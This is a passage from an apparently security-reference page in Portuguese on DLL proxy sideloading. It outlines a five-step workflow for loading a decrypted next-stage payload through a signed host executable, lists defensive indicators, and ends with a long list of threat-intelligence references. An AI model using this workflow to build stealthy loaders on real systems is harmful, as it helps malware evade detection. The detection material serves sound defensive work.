- Procurar apenas uma `DllMain` suspeita deixa passar esse padrão se o comportamento interessante ocorrer depois que o ponto de entrada do host for corrigido e uma thread secundária for iniciada.

Fluxo de trabalho mínimo
1. Copie o EXE do host assinado e determine qual DLL ele resolve a partir do diretório local.
2. Crie uma DLL proxy que exporte as mesmas funções e as encaminhe para a DLL legítima.
3. Em `DllMain(DLL_PROCESS_ATTACH)`, crie uma thread de trabalho.
4. Nessa thread, corrija o ponto de entrada do host ou a rotina de início da thread principal para que ela fique em loop em `Sleep`.
5. Descriptografe o nome/configuração da DLL do próximo estágio e chame `LoadLibrary` ou mapeie manualmente a carga útil.

Indicadores defensivos
- Processos assinados carregando `version.dll` ou bibliotecas comuns semelhantes de seu próprio diretório de aplicativo, em vez de `System32`.
- Correções de memória no ponto de entrada do processo logo após o carregamento da imagem, especialmente saltos/chamadas redirecionados para `Sleep`/`SleepEx`.
- Threads criadas por uma DLL proxy que chamam imediatamente `LoadLibrary` em uma segunda DLL com nome descriptografado.
- DLLs proxy com todas as exportações colocadas ao lado de executáveis de fornecedores em diretórios de staging graváveis, como `ProgramData`, `%TEMP%` ou caminhos de arquivos compactados extraídos.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Red Canary – Insights de inteligência: janeiro de 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Escalonamento de privilégios usando TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Loja Microsoft - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: sequestro de DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Sequestro de DLL no Windows. Exemplo simples em C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore implanta novo malware que tem a Europa como alvo](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: quando o sequestro de DLL encontra os auxiliares do Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Monitor de Processos do Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Doppelgängers digitais: anatomia de campanhas de personificação em evolução que distribuem o Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Interesses convergentes: análise de grupos de ameaças que têm como alvo um governo do Sudeste Asiático](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Por dentro do Ink Dragon: revelando a rede de retransmissão e o funcionamento interno de uma operação ofensiva furtiva](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – O backdoor Chrysalis: uma análise aprofundada do conjunto de ferramentas do Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: cadeia ZipSlip → sequestro de DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Rastreamento das campanhas de espionagem de 2026 do APT iraniano Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – elemento `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – elemento `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – elemento `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – elemento `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – elemento `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – elemento `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Rápidos e furiosos: operações do Nimbus Manticore durante o conflito iraniano](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Ações de tarefa](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 tem como alvo governos do Sudeste Asiático e infraestrutura crítica](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Reconstruindo e detectando o sequestro da ordem de pesquisa de DLL do Windows com o Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Criando bibliotecas nativas com Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Exportações nativas com Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Ordem de pesquisa de bibliotecas de vínculo dinâmico](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Formato PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Descobrindo uma variante do SectopRAT incorporada em software legítimo](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Roubando o LIGHTSHOW (Parte Um)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operação FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Estrutura de carregamento .NET baseada em XAML do NetamLoader](https://securelist.com/netamloader/121676)
- [36] [Pesquisa da ESET – SlippyNunchucks sequestra o mecanismo de promoção da marca do método de entrada Sogou](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Unidade 42 – QUIC e Covert: novos RATs baseados em HTTP/3 têm como alvo governos do Sudeste Asiático](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
